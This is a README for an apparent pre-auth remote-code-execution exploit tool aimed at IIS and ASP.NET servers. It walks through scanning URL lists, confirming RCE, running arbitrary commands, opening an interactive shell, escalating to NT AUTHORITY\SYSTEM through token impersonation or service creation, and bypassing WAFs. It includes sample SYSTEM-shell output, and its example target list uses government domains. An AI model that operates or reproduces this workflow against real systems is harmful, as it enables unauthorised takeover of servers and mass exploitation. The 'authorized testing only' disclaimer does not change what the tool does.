# NemesIIS - CVE-2026-142748

![NemesIIS Screenshot](assets/screenshot.png)

**Pre-Auth RCE Scanner & Exploit Tool for IIS + ASP.NET Framework**

> Developed by **sp4rt3n**
> For authorized security assessments only


## About

**CVE-2026-142748 (NemesIIS)** is a critical pre-authentication remote code execution vulnerability in Microsoft IIS combined with classic ASP.NET on .NET Framework. An unauthenticated attacker can send a specially crafted URL that IIS routes through the WinSxS component store, causing ASP.NET to compile and execute attacker-controlled VB.NET code.

- **CVSS:** 9.8 Critical
- **EPSS:** 0.99 (top 1% exploitation probability)
- **CISA KEV:** Yes - actively exploited in the wild
- **Wormable:** Yes - no credentials required
- **Patch:** December 8, 2026 .NET Framework Security Update

This tool covers the full assessment workflow - passive detection through active exploitation - in a single script.


## Features

| Mode | What it does |
|---|---|
| **Detection** | Passive IIS/ASP.NET fingerprinting (T1-T9), patch probe, WinSxS traversal probe |
| **Batch scan** | Multi-threaded scan of a URL list with CSV/JSON/HTML report output |
| **Exploit check** | Confirms RCE via VB.NET X-Marker injection (no user command) |
| **Command exec** | Runs arbitrary commands on the target via `WScript.Shell` |
| **Interactive shell** | Persistent command shell on exploitable targets |
| **SYSTEM escalation** | Auto-escalates to `NT AUTHORITY\SYSTEM` after exploit via `--system` |
| **WAF bypass** | Case-alternation, backslash, and combo path variants to bypass WAF rules |
| **Scan cache** | Caches detection results locally - exploit mode skips re-scanning |


## Requirements

```
Python 3.8+
requests
urllib3
```

Install dependencies:

```bash
pip install requests urllib3
```


## Installation

```bash
git clone https://github.com/sp4rt3n/nemesiis.git
cd nemesiis
pip install requests urllib3
python nemesiis.py --help
```


## Usage

### Scan a single target

```bash
python nemesiis.py -t https://target.example.com
```

### Scan a list of targets

```bash
python nemesiis.py -f targets.txt
```

`targets.txt` - one URL per line, `#` for comments:

```
https://example.gov.lk
another.gov.lk
# this line is ignored
```

### Save reports

```bash
python nemesiis.py -f targets.txt -H report.html -o report.csv -j report.json
```


## Exploit Mode

> **AUTHORISED USE ONLY. Written permission required for every target.**

### Confirm RCE (no command run)

```bash
python nemesiis.py -t https://target.example.com --exploit
```

### Run a command

```bash
python nemesiis.py -t https://target.example.com --exploit --cmd "whoami /all"
python nemesiis.py -t https://target.example.com --exploit --cmd "systeminfo"
python nemesiis.py -t https://target.example.com --exploit --cmd "ipconfig /all"
```

### Interactive shell

```bash
python nemesiis.py -t https://target.example.com --exploit --shell
```

Shell aliases available inside the session:

| Alias | Expands to |
|---|---|
| `sysinfo` | `systeminfo` |
| `users` | `net user` |
| `procs` | `tasklist /v` |
| `netcons` | `netstat -ano` |
| `privs` | `whoami /priv` |
| `groups` | `whoami /groups` |

### NT AUTHORITY\SYSTEM escalation

After confirming RCE, `--system` auto-detects the best privilege escalation method and escalates to `NT AUTHORITY\SYSTEM`:

```bash
python nemesiis.py -t https://target.example.com --exploit --system
```

With an interactive SYSTEM shell:

```bash
python nemesiis.py -t https://target.example.com --exploit --system --shell
```

**What it does:**

1. Runs `whoami /priv` to enumerate available privileges
2. Auto-selects escalation method:
   - **SeImpersonatePrivilege** (most common on IIS app pools) — named pipe impersonation via inline C#
   - **SeAssignPrimaryTokenPrivilege** — CreateProcessAsUser token swap
   - **Fallback** — `sc.exe` service creation running as LocalSystem
3. Verifies escalation with `whoami` — confirms `nt authority\system`
4. Opens SYSTEM shell with prompt: `nemes[SYSTEM|cmd]@HOSTNAME>`

Example output:

```
[*] Privilege check...
    Current user  : iis apppool\pay
    SeImpersonatePrivilege : ENABLED
    Method selected        : Named pipe impersonation (C#)

[*] Escalating to NT AUTHORITY\SYSTEM...
[+] SYSTEM shell confirmed: nt authority\system

  Privilege : SYSTEM (impersonate)
  Host      : WIN-PAY01
  OS        : Windows Server 2019 Standard (10.0.17763)

nemes[SYSTEM|cmd]@WIN-PAY01>
```

### WAF bypass

```bash
python nemesiis.py -t https://target.example.com --exploit --shell --waf-bypass
```

### Fast mode (top 6 components only)

```bash
python nemesiis.py -t https://target.example.com --exploit --fast
```

### Filter by architecture

```bash
python nemesiis.py -t https://target.example.com --exploit --arch amd64
```

### Use through a proxy (Burp Suite etc.)

```bash
python nemesiis.py -t https://target.example.com --exploit --shell --proxy http://127.0.0.1:8080
```


## Scan Cache

Detection results are cached in `.nemesiis_cache.json` (TTL: 24 hours). When you run `--exploit` or `--shell` on a previously scanned target, the detection phase is skipped instantly.

```bash
# Force fresh scan
python nemesiis.py -t https://target.example.com --no-cache --exploit

# Change cache TTL to 1 hour
python nemesiis.py -t https://target.example.com --cache-ttl 1 --exploit

# Clear all cached results
python nemesiis.py --clear-cache -t dummy
```


## All Options

```
Target:
  -t, --target URL       Single target URL
  -f, --file URLS.TXT    File with target URLs (one per line)

Scan tuning:
  --threads N            Parallel threads (default: 10)
  --timeout SEC          Request timeout in seconds (default: 12)
  --retries N            Retries per URL (default: 2)
  --no-deep              Skip aspnet_client / error-page / .axd probes
  --no-patch-probe       Skip T7 patch probe
  --no-winsxs-probe      Skip T10 WinSxS traversal probe
  --winsxs-file FILE     Custom WinSxS component list (overrides built-in)

Exploit:
  -e, --exploit          Confirm RCE via VB.NET header marker
  --cmd COMMAND          Run command on exploitable target
  --shell                Interactive shell on exploitable target
  --system               Escalate to NT AUTHORITY\SYSTEM after exploit
                         (auto-detects: SeImpersonatePrivilege, service creation)
  --waf-bypass           Try WAF bypass path variants
  --arch x86|amd64|arm64|all   Filter WinSxS component list by CPU arch
  --fast                 Top 6 components only (faster)
  --exploit-mode header|body   Output mode (default: header)
  --lang vb|cs|auto      Payload language (default: auto)
  --proxy URL            Proxy for exploit requests

Cache:
  --no-cache             Ignore cache, force fresh scan
  --cache-ttl HOURS      Cache TTL in hours (default: 24)
  --clear-cache          Delete cache file and exit

Output:
  -o, --csv FILE.CSV     CSV report
  -j, --json FILE.JSON   JSON report
  -H, --html FILE.HTML   HTML report
  --high-only            Show only HIGH/COMPROMISED results
  --no-color             Disable ANSI colours
```


## Detection Techniques

| ID | Technique |
|---|---|
| T1 | HTTP response headers (Server, X-Powered-By, X-AspNet-Version) |
| T2 | Cookie name inspection (ASP.NET_SessionId, .ASPXAUTH) |
| T3 | Response body scan (__VIEWSTATE, NEMESIIS-RCE marker) |
| T4 | /aspnet_client/ probe - CLR version + webshell drop zone |
| T5 | Error-page version extraction |
| T6 | ScriptResource/WebResource.axd handler probe |
| T7 | Patch probe - `/(X(A))/<260s>+U+2028+rand.aspx` |
| T8 | Exact build classification vs. MSRC fixed builds |
| T9 | Webshell drop zone scan (/App_Start/, /Config/) |
| T10 | WinSxS traversal probe - 25 priority + 31 extended components |


## Patch Status

| Result | Meaning |
|---|---|
| `PATCHED` | HTTP 400 <=16 bytes - IIS-level rejection confirmed |
| `UNPATCHED` | Build < MSRC fixed build - not patched |
| `WAF BLOCKED` | WAF intercepted probe - does **not** mean patched |
| `NOT DETECTED` | Server processed exploit-shaped path |


## Related CVEs

Apply all three updates:

| CVE | Description |
|---|---|
| CVE-2026-142748 | NemesIIS - Dec 8 .NET Framework security update |
| CVE-2026-145705 | iis2bleed - machineKey leak; Dec cumulative update |
| CVE-2026-105519 | IIS Forms Auth bypass - separate out-of-band update |


## Disclaimer

This tool is for **authorized security testing only**. Use it only on systems you own or have written authorization to test. Unauthorized use against any system is illegal. The developer accepts no liability for misuse.


*sp4rt3n*
